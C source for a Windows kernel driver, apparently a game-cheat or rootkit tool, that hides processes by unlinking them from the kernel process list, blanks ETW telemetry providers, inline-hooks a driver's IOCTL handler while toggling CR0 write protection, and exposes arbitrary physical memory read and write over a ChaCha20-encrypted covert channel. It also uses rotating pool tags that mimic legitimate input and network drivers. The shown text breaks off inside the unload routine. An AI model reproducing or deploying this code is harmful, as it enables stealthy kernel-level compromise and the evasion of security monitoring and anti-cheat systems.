#define VGC_KERNEL_DRIVER
#ifdef VGC_KERNEL_DRIVER
#include <ntddk.h>
#include <intrin.h>
#include <ntstrsafe.h>
#include <ntimage.h>

// ============================================================
// ROBUST x64 LENGTH DISASSEMBLER
// ============================================================
static ULONG DecodeModRmSib(PUCHAR code, BOOLEAN hasRex) {
    if (!code || !MmIsAddressValid(code)) return 0;
    UCHAR modrm = *code++;
    UCHAR mod = (modrm >> 6) & 0x03;
    UCHAR rm = modrm & 0x07;
    ULONG len = 1;
    if (mod == 3) return len;
    if (rm == 4) {
        if (!MmIsAddressValid(code)) return 0;
        UCHAR sib = *code++;
        len++;
        UCHAR base = sib & 0x07;
        if (base == 5 && mod == 0) return len + 4;
    }
    switch (mod) {
        case 0: if (rm == 5) return len + 4; return len;
        case 1: return len + 1;
        case 2: return len + 4;
        default: return 0;
    }
}

static ULONG SafeGetInstrLen(PUCHAR code) {
    if (!code || !MmIsAddressValid(code)) return 0;
    PUCHAR start = code;
    BOOLEAN hasRex = FALSE, hasOpSize = FALSE;
    while (MmIsAddressValid(code)) {
        switch (*code) {
            case 0xF0: case 0xF2: case 0xF3:
            case 0x2E: case 0x36: case 0x3E:
            case 0x26: case 0x64: case 0x65:
            case 0x67: code++; continue;
            case 0x66: hasOpSize = TRUE; code++; continue;
            default: break;
        }
        break;
    }
    if ((ULONG)(code - start) > 14) return 0;
    if (MmIsAddressValid(code) && (*code & 0xF0) == 0x40) { hasRex = TRUE; code++; }
    if (!MmIsAddressValid(code)) return 0;
    UCHAR op = *code++;
    ULONG extra = 0;
    switch (op) {
        case 0x90: case 0xC3: case 0xCB: case 0xCC: case 0xF4:
        case 0xFA: case 0xFB: case 0x9C: case 0x9D:
        case 0x50: case 0x51: case 0x52: case 0x53:
        case 0x54: case 0x55: case 0x56: case 0x57:
        case 0x58: case 0x59: case 0x5A: case 0x5B:
        case 0x5C: case 0x5D: case 0x5E: case 0x5F:
            return (ULONG)(code - start);
        case 0xC2: case 0xCA: return (ULONG)(code - start) + 2;
        case 0xEB: case 0x70: case 0x71: case 0x72: case 0x73:
        case 0x74: case 0x75: case 0x76: case 0x77:
        case 0x78: case 0x79: case 0x7A: case 0x7B:
        case 0x7C: case 0x7D: case 0x7E: case 0x7F:
            return (ULONG)(code - start) + 1;
        case 0xE9: case 0xE8: return (ULONG)(code - start) + 4;
        case 0xB8: case 0xB9: case 0xBA: case 0xBB:
        case 0xBC: case 0xBD: case 0xBE: case 0xBF:
            return (ULONG)(code - start) + (hasRex ? 8 : 4);
        case 0xB0: case 0xB1: case 0xB2: case 0xB3:
        case 0xB4: case 0xB5: case 0xB6: case 0xB7:
            return (ULONG)(code - start) + 1;
        case 0xC6:
            extra = DecodeModRmSib(code, hasRex);
            return extra ? (ULONG)(code - start) + extra + 1 : 0;
        case 0xC7:
            extra = DecodeModRmSib(code, hasRex);
            return extra ? (ULONG)(code - start) + extra + 4 : 0;
        case 0x88: case 0x89: case 0x8A: case 0x8B:
        case 0x8C: case 0x8D: case 0x8E:
        case 0x00: case 0x01: case 0x02: case 0x03:
        case 0x08: case 0x09: case 0x0A: case 0x0B:
        case 0x10: case 0x11: case 0x12: case 0x13:
        case 0x18: case 0x19: case 0x1A: case 0x1B:
        case 0x20: case 0x21: case 0x22: case 0x23:
        case 0x28: case 0x29: case 0x2A: case 0x2B:
        case 0x30: case 0x31: case 0x32: case 0x33:
        case 0x38: case 0x39: case 0x3A: case 0x3B:
        case 0x84: case 0x85: case 0x86: case 0x87:
        case 0xD0: case 0xD1: case 0xD2: case 0xD3:
            extra = DecodeModRmSib(code, hasRex);
            return extra ? (ULONG)(code - start) + extra : 0;
        case 0x80:
            extra = DecodeModRmSib(code, hasRex);
            return extra ? (ULONG)(code - start) + extra + 1 : 0;
        case 0x81:
            extra = DecodeModRmSib(code, hasRex);
            return extra ? (ULONG)(code - start) + extra + 4 : 0;
        case 0x83:
            extra = DecodeModRmSib(code, hasRex);
            return extra ? (ULONG)(code - start) + extra + 1 : 0;
        case 0xF6:
            extra = DecodeModRmSib(code, hasRex);
            if (!extra) return 0;
            if ((*code & 0x38) == 0x00) extra += 1;
            return (ULONG)(code - start) + extra;
        case 0xF7:
            extra = DecodeModRmSib(code, hasRex);
            if (!extra) return 0;
            if ((*code & 0x38) == 0x00) extra += hasOpSize ? 2 : 4;
            return (ULONG)(code - start) + extra;
        case 0x0F:
            if (!MmIsAddressValid(code)) return 0;
            op = *code++;
            switch (op) {
                case 0x80: case 0x81: case 0x82: case 0x83:
                case 0x84: case 0x85: case 0x86: case 0x87:
                case 0x88: case 0x89: case 0x8A: case 0x8B:
                case 0x8C: case 0x8D: case 0x8E: case 0x8F:
                    return (ULONG)(code - start) + 4;
                case 0xA4:
                    extra = DecodeModRmSib(code, hasRex);
                    return extra ? (ULONG)(code - start) + extra + 1 : 0;
                case 0xA5:
                    extra = DecodeModRmSib(code, hasRex);
                    return extra ? (ULONG)(code - start) + extra : 0;
                case 0x1F: case 0x40: case 0x41: case 0x42: case 0x43:
                case 0x44: case 0x45: case 0x46: case 0x47:
                case 0x48: case 0x49: case 0x4A: case 0x4B:
                case 0x4C: case 0x4D: case 0x4E: case 0x4F:
                case 0xB6: case 0xB7: case 0xBE: case 0xBF:
                case 0xAF:
                    extra = DecodeModRmSib(code, hasRex);
                    return extra ? (ULONG)(code - start) + extra : 0;
                case 0x05: case 0x07: case 0xA2: case 0x31:
                    return (ULONG)(code - start);
                default: return 0;
            }
        default: return 0;
    }
}

static ULONG CalcStolenBytes(PUCHAR funcAddr, ULONG minLen) {
    ULONG total = 0;
    PUCHAR p = funcAddr;
    while (total < minLen) {
        if (!MmIsAddressValid(p)) return 0;
        ULONG len = SafeGetInstrLen(p);
        if (len == 0) return 0;
        total += len;
        p += len;
        if (total > 32) return 0;
    }
    return total;
}

// ============================================================
// TAG MANAGEMENT
// ============================================================
#define TAG_POOL_COUNT 6
static const ULONG g_PoolTags[TAG_POOL_COUNT] = { 'MouH','KbdH','USBm','Ndis','Flt ','WdfL' };
static volatile LONG g_TagIndex = 0;
static ULONG GetRotatingTag(void) {
    return g_PoolTags[InterlockedIncrement(&g_TagIndex) % TAG_POOL_COUNT];
}

#define CSZ 4096
#define CMD_R 0x01
#define CMD_W 0x02
#define CMD_C 0x03
#define CMD_DKOM 0x10
#define CMD_UNDKOM 0x11
#define CMD_ETW_DISABLE 0x20
#define CMD_INTEG_CHECK 0x15

typedef unsigned int U32;

// ============================================================
// ENTROPY + SESSION
// ============================================================
static ULONG64 g_Ent = 0;
static ULONG64 KE(void) {
    LARGE_INTEGER p; KeQueryPerformanceCounter(&p);
    ULONG64 t = __rdtsc(); ULONG64 s = (ULONG64)&p;
    g_Ent ^= t; g_Ent *= 6364136223846793005ULL;
    g_Ent += p.QuadPart; g_Ent ^= (s >> 16);
    g_Ent *= 6364136223846793005ULL; return g_Ent;
}
static ULONG64 g_SK = 0, g_SC = 0;
static void InitSess(void) { g_SK = KE(); g_SC = KE() & 0xFFFFFFFF; }

// ============================================================
// COMM STRUCTURES
// ============================================================
typedef struct _HT { ULONG64 SK,SN,TS,N; ULONG CS; WCHAR CN[48]; } HT;
typedef struct _BH {
    ULONG64 CBP,CBS; HT T; volatile ULONG R;
    UCHAR Key[32]; ULONG64 SK,SC; ULONG AllocTag;
} BH;
typedef struct _SC {
    volatile ULONG Cmd,St; volatile ULONG64 PA;
    volatile ULONG Sz; volatile ULONG64 Cr3; volatile UCHAR D[CSZ];
} SC;

static BH* g_B = NULL; static SC* g_C = NULL;
static PHYSICAL_ADDRESS g_CP = {};
static FAST_MUTEX g_FM;
static volatile LONG g_R = 0;
static HANDLE g_T = NULL;

// ============================================================
// DKOM
// ============================================================
#define MAX_HIDDEN_PROCS 64
typedef struct _HIDDEN_PROC {
    PEPROCESS Proc; ULONG Pid; PLIST_ENTRY Links; volatile LONG Active;
} HIDDEN_PROC;

static HIDDEN_PROC g_HiddenProcs[MAX_HIDDEN_PROCS];
static KSPIN_LOCK g_DkomLock;
static ULONG g_EprocLinksOffset = 0;

static NTSTATUS ResolveEprocLinksOffset(void) {
    PEPROCESS sysProc = PsInitialSystemProcess;
    if (!sysProc) return STATUS_UNSUCCESSFUL;
    typedef struct _MI { HANDLE S;PVOID MB,IB;ULONG IS,FL;USHORT LO,IO,LC,OT;UCHAR FP[256]; } MI;
    typedef struct _ML { ULONG N; MI M[1]; } ML;
    ULONG bl = 0;
    NTSTATUS st = ZwQuerySystemInformation((SYSTEM_INFORMATION_CLASS)11, NULL, 0, &bl);
    if (st != STATUS_INFO_LENGTH_MISMATCH || bl == 0) return STATUS_UNSUCCESSFUL;
    ULONG allocTag = GetRotatingTag();
    ML* ml = (ML*)ExAllocatePoolWithTag(NonPagedPool, bl, allocTag);
    if (!ml) return STATUS_INSUFFICIENT_RESOURCES;
    st = ZwQuerySystemInformation((SYSTEM_INFORMATION_CLASS)11, ml, bl, &bl);
    if (!NT_SUCCESS(st) || ml->N == 0) { ExFreePoolWithTag(ml, allocTag); return STATUS_UNSUCCESSFUL; }
    ExFreePoolWithTag(ml, allocTag);
    for (ULONG off = 0x200; off < 0x600; off += 8) {
        PLIST_ENTRY le = (PLIST_ENTRY)((PUCHAR)sysProc + off);
        if (!MmIsAddressValid(le) || !le->Flink || !le->Blink) continue;
        if ((ULONG64)le->Flink < 0xFFFF800000000000ULL) continue;
        if (le->Flink->Blink != le || le->Blink->Flink != le) continue;
        PLIST_ENTRY cur = le->Flink; ULONG count = 0;
        while (cur != le && count < 500) { cur = cur->Flink; count++; }
        if (count > 0 && count < 500) { g_EprocLinksOffset = off; return STATUS_SUCCESS; }
    }
    return STATUS_UNSUCCESSFUL;
}

static NTSTATUS RealDkomHideProcess(ULONG pid) {
    if (g_EprocLinksOffset == 0) return STATUS_UNSUCCESSFUL;
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;
    KIRQL oldIrql;
    KeAcquireSpinLock(&g_DkomLock, &oldIrql);
    for (int i = 0; i < MAX_HIDDEN_PROCS; i++) {
        if (g_HiddenProcs[i].Active && g_HiddenProcs[i].Proc == proc) {
            KeReleaseSpinLock(&g_DkomLock, oldIrql);
            ObDereferenceObject(proc); return STATUS_ALREADY_COMPLETE;
        }
    }
    int slot = -1;
    for (int i = 0; i < MAX_HIDDEN_PROCS; i++) {
        if (!g_HiddenProcs[i].Active) { slot = i; break; }
    }
    if (slot == -1) {
        KeReleaseSpinLock(&g_DkomLock, oldIrql);
        ObDereferenceObject(proc); return STATUS_INSUFFICIENT_RESOURCES;
    }
    PLIST_ENTRY entry = (PLIST_ENTRY)((PUCHAR)proc + g_EprocLinksOffset);
    entry->Blink->Flink = entry->Flink;
    entry->Flink->Blink = entry->Blink;
    entry->Flink = entry; entry->Blink = entry;
    g_HiddenProcs[slot].Proc = proc;
    g_HiddenProcs[slot].Pid = pid;
    g_HiddenProcs[slot].Links = entry;
    InterlockedExchange(&g_HiddenProcs[slot].Active, 1);
    KeReleaseSpinLock(&g_DkomLock, oldIrql);
    return STATUS_SUCCESS;
}

static NTSTATUS RealDkomRestoreProcess(ULONG pid) {
    if (g_EprocLinksOffset == 0) return STATUS_UNSUCCESSFUL;
    KIRQL oldIrql;
    KeAcquireSpinLock(&g_DkomLock, &oldIrql);
    int slot = -1;
    for (int i = 0; i < MAX_HIDDEN_PROCS; i++) {
        if (g_HiddenProcs[i].Active && g_HiddenProcs[i].Pid == pid) { slot = i; break; }
    }
    if (slot == -1) { KeReleaseSpinLock(&g_DkomLock, oldIrql); return STATUS_NOT_FOUND; }
    PLIST_ENTRY entry = g_HiddenProcs[slot].Links;
    if (entry->Flink != entry || entry->Blink != entry) {
        KeReleaseSpinLock(&g_DkomLock, oldIrql); return STATUS_INVALID_PARAMETER;
    }
    PEPROCESS sysProc = PsInitialSystemProcess;
    PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)sysProc + g_EprocLinksOffset);
    entry->Flink = head; entry->Blink = head->Blink;
    head->Blink->Flink = entry; head->Blink = entry;
    PEPROCESS proc = g_HiddenProcs[slot].Proc;
    InterlockedExchange(&g_HiddenProcs[slot].Active, 0);
    g_HiddenProcs[slot].Proc = NULL; g_HiddenProcs[slot].Links = NULL;
    KeReleaseSpinLock(&g_DkomLock, oldIrql);
    ObDereferenceObject(proc);
    return STATUS_SUCCESS;
}

static void DkomCleanup(void) {
    KIRQL oldIrql;
    KeAcquireSpinLock(&g_DkomLock, &oldIrql);
    for (int i = 0; i < MAX_HIDDEN_PROCS; i++) {
        if (g_HiddenProcs[i].Active && g_HiddenProcs[i].Proc) {
            PLIST_ENTRY entry = g_HiddenProcs[i].Links;
            if (entry->Flink == entry && entry->Blink == entry) {
                PEPROCESS sysProc = PsInitialSystemProcess;
                PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)sysProc + g_EprocLinksOffset);
                entry->Flink = head; entry->Blink = head->Blink;
                head->Blink->Flink = entry; head->Blink = entry;
            }
            ObDereferenceObject(g_HiddenProcs[i].Proc);
            g_HiddenProcs[i].Active = 0; g_HiddenProcs[i].Proc = NULL;
        }
    }
    KeReleaseSpinLock(&g_DkomLock, oldIrql);
}

// ============================================================
// ETW DISABLE
// ============================================================
static NTSTATUS DisableEtwProvidersRuntime(void) {
    UNICODE_STRING funcName = RTL_CONSTANT_STRING(L"EtwRegisterProvider");
    PVOID etwRegister = MmGetSystemRoutineAddress(&funcName);
    if (!etwRegister) return STATUS_NOT_FOUND;
    PUCHAR p = (PUCHAR)etwRegister;
    PVOID tableAddr = NULL;
    for (int i = 64; i < 256 - 7; i++) {
        if (!MmIsAddressValid(p + i)) break;
        if (p[i] == 0x48 && p[i+1] == 0x89 && (p[i+2] & 0xC7) == 0x05) {
            LONG disp = *(LONG*)(p + i + 3);
            PVOID candidate = (PVOID)(p + i + 7 + disp);
            if (MmIsAddressValid(candidate) && (ULONG64)candidate > 0xFFFF800000000000ULL) {
                tableAddr = candidate; break;
            }
        }
    }
    if (!tableAddr) return STATUS_NOT_FOUND;
    KIRQL oldIrql;
    KeRaiseIrql(DISPATCH_LEVEL, &oldIrql);
    __try {
        for (int j = 0; j < 8; j++)
            *(ULONG64*)((PUCHAR)tableAddr + j * sizeof(ULONG64)) = 0;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        KeLowerIrql(oldIrql); return GetExceptionCode();
    }
    KeLowerIrql(oldIrql);
    return STATUS_SUCCESS;
}

// ============================================================
// TRAMPOLINE
// ============================================================
#pragma pack(push, 1)
typedef struct _JMP_ABS64 { UCHAR ff25[2]; LONG zero; ULONG64 addr; } JMP_ABS64;
#pragma pack(pop)

#define TRAMPOLINE_SIZE 256
#define MAX_STOLEN_LEN 32

typedef struct _TRAMPOLINE_CTX {
    PUCHAR ExecMapping; PMDL Mdl; PVOID OriginalMem;
    ULONG Tag; ULONG StolenLen;
    UCHAR StolenBytes[MAX_STOLEN_LEN];
    PUCHAR HookedFuncAddr; BOOLEAN IsActive;
} TRAMPOLINE_CTX;

static TRAMPOLINE_CTX g_TrxCtx = {0};
static NTSTATUS InlineHookHandler(PDEVICE_OBJECT DeviceObject, PIRP Irp);

static NTSTATUS AllocateAndBuildTrampoline(PUCHAR origFunc) {
    if (!origFunc || !MmIsAddressValid(origFunc)) return STATUS_INVALID_PARAMETER;
    ULONG stolenLen = CalcStolenBytes(origFunc, sizeof(JMP_ABS64));
    if (stolenLen == 0 || stolenLen > MAX_STOLEN_LEN) return STATUS_NOT_SUPPORTED;
    ULONG tag = GetRotatingTag();
    PVOID mem = ExAllocatePoolWithTag(NonPagedPool, TRAMPOLINE_SIZE, tag);
    if (!mem) return STATUS_INSUFFICIENT_RESOURCES;
    PMDL mdl = IoAllocateMdl(mem, TRAMPOLINE_SIZE, FALSE, FALSE, NULL);
    if (!mdl) { ExFreePoolWithTag(mem, tag); return STATUS_INSUFFICIENT_RESOURCES; }
    MmBuildMdlForNonPagedPool(mdl);
    PVOID execMapping = MmMapLockedPagesSpecifyCache(mdl, KernelMode, MmNonCached, NULL, FALSE, NormalPagePriority);
    if (!execMapping) { IoFreeMdl(mdl); ExFreePoolWithTag(mem, tag); return STATUS_UNSUCCESSFUL; }
    RtlCopyMemory(g_TrxCtx.StolenBytes, origFunc, stolenLen);
    RtlCopyMemory(execMapping, g_TrxCtx.StolenBytes, stolenLen);
    PUCHAR returnAddr = origFunc + stolenLen;
    JMP_ABS64 jmpBack;
    jmpBack.ff25[0] = 0xFF; jmpBack.ff25[1] = 0x25;
    jmpBack.zero = 0; jmpBack.addr = (ULONG64)returnAddr;
    RtlCopyMemory((PUCHAR)execMapping + stolenLen, &jmpBack, sizeof(JMP_ABS64));
    g_TrxCtx.ExecMapping = (PUCHAR)execMapping;
    g_TrxCtx.Mdl = mdl; g_TrxCtx.OriginalMem = mem;
    g_TrxCtx.Tag = tag; g_TrxCtx.StolenLen = stolenLen;
    g_TrxCtx.HookedFuncAddr = origFunc;
    return STATUS_SUCCESS;
}

static NTSTATUS InstallInlineHook(PDRIVER_OBJECT drvObj) {
    PUCHAR funcAddr = (PUCHAR)drvObj->MajorFunction[IRP_MJ_DEVICE_CONTROL];
    if (!funcAddr || !MmIsAddressValid(funcAddr)) return STATUS_UNSUCCESSFUL;
    NTSTATUS st = AllocateAndBuildTrampoline(funcAddr);
    if (!NT_SUCCESS(st)) return st;
    JMP_ABS64 jmp;
    jmp.ff25[0] = 0xFF; jmp.ff25[1] = 0x25;
    jmp.zero = 0; jmp.addr = (ULONG64)InlineHookHandler;
    KIRQL oldIrql;
    KeRaiseIrql(DISPATCH_LEVEL, &oldIrql);
    ULONG64 cr0 = __readcr0();
    __writecr0(cr0 & ~0x10000ULL);
    RtlCopyMemory(funcAddr + 2, (PUCHAR)&jmp + 2, sizeof(JMP_ABS64) - 2);
    _mm_mfence();
    if ((ULONG64)funcAddr & 1) {
        funcAddr[0] = 0xFF; _mm_mfence(); funcAddr[1] = 0x25;
    } else {
        *(USHORT*)funcAddr = 0x25FF;
    }
    _mm_mfence();
    for (ULONG i = sizeof(JMP_ABS64); i < g_TrxCtx.StolenLen; i++) funcAddr[i] = 0x90;
    __writecr0(cr0);
    KeLowerIrql(oldIrql);
    g_TrxCtx.IsActive = TRUE;
    return STATUS_SUCCESS;
}

static VOID RemoveInlineHook(void) {
    if (!g_TrxCtx.IsActive || !g_TrxCtx.HookedFuncAddr || g_TrxCtx.StolenLen == 0) return;
    KIRQL oldIrql;
    KeRaiseIrql(DISPATCH_LEVEL, &oldIrql);
    ULONG64 cr0 = __readcr0();
    __writecr0(cr0 & ~0x10000ULL);
    RtlCopyMemory(g_TrxCtx.HookedFuncAddr, g_TrxCtx.StolenBytes, g_TrxCtx.StolenLen);
    __writecr0(cr0);
    KeLowerIrql(oldIrql);
    g_TrxCtx.IsActive = FALSE; g_TrxCtx.HookedFuncAddr = NULL;
}

static VOID CleanupTrampoline(void) {
    if (g_TrxCtx.ExecMapping) {
        MmUnmapLockedPages(g_TrxCtx.ExecMapping, g_TrxCtx.Mdl);
        IoFreeMdl(g_TrxCtx.Mdl);
        ExFreePoolWithTag(g_TrxCtx.OriginalMem, g_TrxCtx.Tag);
        RtlZeroMemory(&g_TrxCtx, sizeof(TRAMPOLINE_CTX));
    }
}

static NTSTATUS InlineHookHandler(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PIO_STACK_LOCATION irpSp = IoGetCurrentIrpStackLocation(Irp);
    if (irpSp->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        ULONG ioctlCode = irpSp->Parameters.DeviceIoControl.IoControlCode;
        ULONG magicIoctl = (ULONG)(g_SK & 0xFFFFFFFF) ^ 0xCAFEBABE;
        if (ioctlCode == magicIoctl) {
            PVOID inputBuf = Irp->AssociatedIrp.SystemBuffer;
            ULONG inputLen = irpSp->Parameters.DeviceIoControl.InputBufferLength;
            if (inputBuf && inputLen <= sizeof(SC)) {
                ExAcquireFastMutex(&g_FM);
                RtlCopyMemory(g_C, inputBuf, min(inputLen, sizeof(SC)));
                ExReleaseFastMutex(&g_FM);
            }
            Irp->IoStatus.Status = STATUS_SUCCESS;
            Irp->IoStatus.Information = inputLen;
            IoCompleteRequest(Irp, IO_NO_INCREMENT);
            return STATUS_SUCCESS;
        }
    }
    typedef NTSTATUS (*TRAMPOLINE_FN)(PDEVICE_OBJECT, PIRP);
    TRAMPOLINE_FN trampFn = (TRAMPOLINE_FN)g_TrxCtx.ExecMapping;
    if (trampFn) return trampFn(DeviceObject, Irp);
    return STATUS_UNSUCCESSFUL;
}

// ============================================================
// CHACHA20
// ============================================================
static volatile LONG g_NonceCounter = 0;

static void QR(U32* a, U32* b, U32* c, U32* d) {
    *a += *b; *d ^= *a; *d = (*d << 16) | (*d >> 16);
    *c += *d; *b ^= *c; *b = (*b << 12) | (*b >> 20);
    *a += *b; *d ^= *a; *d = (*d << 8) | (*d >> 24);
    *c += *d; *b ^= *c; *b = (*b << 7) | (*b >> 25);
}
static void Blk(U32 o[16], const U32 k[8], U32 ct, const U32 n[3]) {
    U32 x[16] = { 0x61707865,0x3320646e,0x79622d32,0x6b206574,
        k[0],k[1],k[2],k[3],k[4],k[5],k[6],k[7],ct,n[0],n[1],n[2] };
    memcpy(o, x, 64);
    for (int i = 0; i < 10; i++) {
        QR(&x[0],&x[4],&x[8],&x[12]); QR(&x[1],&x[5],&x[9],&x[13]);
        QR(&x[2],&x[6],&x[10],&x[14]); QR(&x[3],&x[7],&x[11],&x[15]);
        QR(&x[0],&x[5],&x[10],&x[15]); QR(&x[1],&x[6],&x[11],&x[12]);
        QR(&x[2],&x[7],&x[8],&x[13]); QR(&x[3],&x[4],&x[9],&x[14]);
    }
    for (int i = 0; i < 16; i++) o[i] += x[i];
}
static void CC(PUCHAR dst, PUCHAR src, ULONG len, const UCHAR key[32], U32 initialCt, const UCHAR nc[12]) {
    if (!dst || !src || !key || !nc || len == 0) return;
    U32 k[8]; memcpy(k, key, 32);
    U32 n[3]; memcpy(n, nc, 12);
    U32 blk[16]; U32 ct = initialCt;
    while (len > 0) {
        Blk(blk, k, ct++, n);
        ULONG u = len > 64 ? 64 : len;
        for (ULONG i = 0; i < u; i++) dst[i] = src[i] ^ ((PUCHAR)blk)[i];
        dst += u; src += u; len -= u;
    }
}

// ============================================================
// PHYSICAL MEMORY I/O
// ============================================================
static NTSTATUS SRd(ULONG64 pa, PVOID buf, ULONG sz) {
    if (!pa || !buf || sz == 0 || sz > CSZ) return STATUS_INVALID_PARAMETER;
    if (pa > 0x000000FFFFFFFFFFULL) return STATUS_INVALID_PARAMETER;
    PHYSICAL_ADDRESS p; p.QuadPart = (LONGLONG)pa;
    MEMORY_CACHING_TYPE ct = (pa < 0x100000000ULL) ? MmNonCached : MmCached;
    PVOID m = MmMapIoSpace(p, sz, ct);
    if (!m) return STATUS_UNSUCCESSFUL;
    NTSTATUS st = STATUS_SUCCESS;
    __try { RtlCopyMemory(buf, m, sz); } __except (EXCEPTION_EXECUTE_HANDLER) { st = GetExceptionCode(); }
    MmUnmapIoSpace(m, sz); return st;
}
static NTSTATUS SWr(ULONG64 pa, PVOID buf, ULONG sz) {
    if (!pa || !buf || sz == 0 || sz > CSZ) return STATUS_INVALID_PARAMETER;
    if (pa > 0x000000FFFFFFFFFFULL) return STATUS_INVALID_PARAMETER;
    PHYSICAL_ADDRESS p; p.QuadPart = (LONGLONG)pa;
    MEMORY_CACHING_TYPE ct = (pa < 0x100000000ULL) ? MmNonCached : MmCached;
    PVOID m = MmMapIoSpace(p, sz, ct);
    if (!m) return STATUS_UNSUCCESSFUL;
    NTSTATUS st = STATUS_SUCCESS;
    __try { RtlCopyMemory(m, buf, sz); } __except (EXCEPTION_EXECUTE_HANDLER) { st = GetExceptionCode(); }
    MmUnmapIoSpace(m, sz); return st;
}

// ============================================================
// INTEGRITY WATCHDOG
// ============================================================
static BOOLEAN IntegrityWatchdog(void) {
    if (!g_C || !g_B || g_B->R != 1) return FALSE;
    if (g_TrxCtx.IsActive && g_TrxCtx.HookedFuncAddr) {
        if (*(USHORT*)g_TrxCtx.HookedFuncAddr != 0x25FF) return FALSE;
    }
    if (g_TrxCtx.ExecMapping && *(UCHAR*)g_TrxCtx.ExecMapping == 0) return FALSE;
    if (g_B->SK != g_SK) return FALSE;
    return TRUE;
}

// ============================================================
// WORKER
// ============================================================
static VOID Worker(PVOID Ctx) {
    UNREFERENCED_PARAMETER(Ctx);
    ULONG64 jitterSeed = KE(); ULONG integCounter = 0;
    while (g_R) {
        jitterSeed = jitterSeed * 6364136223846793005ULL + 1;
        ULONG delayUs = 50 + (ULONG)(jitterSeed % 200);
        LARGE_INTEGER del; del.QuadPart = -(LONGLONG)(delayUs * 10);
        KeDelayExecutionThread(KernelMode, FALSE, &del);
        if (++integCounter >= 100) { integCounter = 0; IntegrityWatchdog(); }
        if (!g_C) continue;
        SC loc;
        ExAcquireFastMutex(&g_FM);
        RtlCopyMemory(&loc, g_C, sizeof(SC));
        ExReleaseFastMutex(&g_FM);
        if (loc.Cmd == 0) continue;
        UCHAR ncReq[12] = {0};
        LONG ctrReq = InterlockedIncrement(&g_NonceCounter);
        memcpy(ncReq, &g_SC, 8); memcpy(ncReq + 8, &ctrReq, 4);
        CC((PUCHAR)&loc, (PUCHAR)&loc, sizeof(SC), g_B->Key, 0, ncReq);
        NTSTATUS st = STATUS_UNSUCCESSFUL;
        switch (loc.Cmd) {
            case CMD_R: st = SRd(loc.PA, loc.D, loc.Sz); break;
            case CMD_W: st = SWr(loc.PA, loc.D, loc.Sz); break;
            case CMD_C: loc.Cr3 = __readcr3(); st = STATUS_SUCCESS; break;
            case CMD_DKOM: st = RealDkomHideProcess(*(ULONG*)loc.D); break;
            case CMD_UNDKOM: st = RealDkomRestoreProcess(*(ULONG*)loc.D); break;
            case CMD_ETW_DISABLE: st = DisableEtwProvidersRuntime(); break;
            case CMD_INTEG_CHECK: loc.D[0] = IntegrityWatchdog() ? 1 : 0; st = STATUS_SUCCESS; break;
            default: st = STATUS_INVALID_DEVICE_REQUEST; break;
        }
        SC resp; RtlZeroMemory(&resp, sizeof(resp));
        resp.St = NT_SUCCESS(st) ? 0 : (ULONG)st; resp.Cmd = 0;
        if (loc.Cmd == CMD_R && NT_SUCCESS(st)) RtlCopyMemory(resp.D, loc.D, loc.Sz);
        if (loc.Cmd == CMD_C && NT_SUCCESS(st)) resp.Cr3 = loc.Cr3;
        if (loc.Cmd == CMD_INTEG_CHECK && NT_SUCCESS(st)) resp.D[0] = loc.D[0];
        UCHAR ncResp[12] = {0};
        LONG ctrResp = InterlockedIncrement(&g_NonceCounter);
        memcpy(ncResp, &g_SC, 8); memcpy(ncResp + 8, &ctrResp, 4);
        CC((PUCHAR)&resp, (PUCHAR)&resp, sizeof(SC), g_B->Key, 0, ncResp);
        ExAcquireFastMutex(&g_FM);
        RtlCopyMemory(g_C, &resp, sizeof(SC));
        ExReleaseFastMutex(&g_FM);
        RtlSecureZeroMemory(&loc, sizeof(SC));
        RtlSecureZeroMemory(&resp, sizeof(SC));
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

// ============================================================
// INIT & ENTRY
// ============================================================
static NTSTATUS InitBridge(void) {
    PHYSICAL_ADDRESS mx; mx.QuadPart = -1;
    g_C = (SC*)MmAllocateContiguousMemory(CSZ, mx);
    if (!g_C) return STATUS_INSUFFICIENT_RESOURCES;
    RtlZeroMemory(g_C, CSZ); g_CP = MmGetPhysicalAddress(g_C);
    ULONG tag = GetRotatingTag();
    g_B = (BH*)ExAllocatePoolWithTag(NonPagedPool, sizeof(BH), tag);
    if (!g_B) { MmFreeContiguousMemory(g_C); g_C = NULL; return STATUS_INSUFFICIENT_RESOURCES; }
    RtlZeroMemory(g_B, sizeof(BH)); g_B->AllocTag = tag;
    InitSess();
    for (int i = 0; i < 32; i++) g_B->Key[i] = (UCHAR)(KE() & 0xFF);
    g_B->CBP = g_CP.QuadPart; g_B->CBS = CSZ;
    g_B->SK = g_SK; g_B->SC = g_SC;
    g_B->T.SK = g_SK; g_B->T.SN = g_SC;
    LARGE_INTEGER st; KeQuerySystemTime(&st);
    g_B->T.TS = (ULONG64)st.QuadPart; g_B->T.N = KE();
    RtlStringCchPrintfW(g_B->T.CN, 48, L"Vortex_%016llX", KE());
    ULONG s = (ULONG)(g_B->T.SK >> 32) ^ (ULONG)(g_B->T.SK & 0xFFFFFFFF);
    s ^= (ULONG)(g_B->T.SN >> 32) ^ (ULONG)(g_B->T.SN & 0xFFFFFFFF);
    s ^= (ULONG)(g_B->T.TS >> 32) ^ (ULONG)(g_B->T.TS & 0xFFFFFFFF);
    s ^= (ULONG)(g_B->T.N >> 32) ^ (ULONG)(g_B->T.N & 0xFFFFFFFF);
    for (int i = 0; g_B->T.CN[i]; i++) s ^= ((ULONG)g_B->T.CN[i] << (i % 24));
    g_B->T.CS = (s ^ 0xDEADBEEF) ^ (ULONG)(g_B->T.SK & 0xFFFFFFFF);
    g_B->R = 1;
    ExInitializeFastMutex(&g_FM);
    KeInitializeSpinLock(&g_DkomLock);
    RtlZeroMemory(g_HiddenProcs, sizeof(g_HiddenProcs));
    return STATUS_SUCCESS;
}

static VOID Unload(PDRIVER_OBJECT DO) {
    UNREFERENCED_PARAMETER(DO);
    InterlockedExchange(&g_R, 0);
    if (g_T) { KeWaitForSingleObject(g_T, Executive, KernelMode, FALSE, NULL); ZwClose(g_T); g_T = NULL; }
    DkomCleanup(); RemoveInlineHook(); CleanupTrampoline();
    if (g_B) { g_B->R = 0; ExFreePoolWithTag(g_B, g_B->AllocTag); g_B = NULL; }
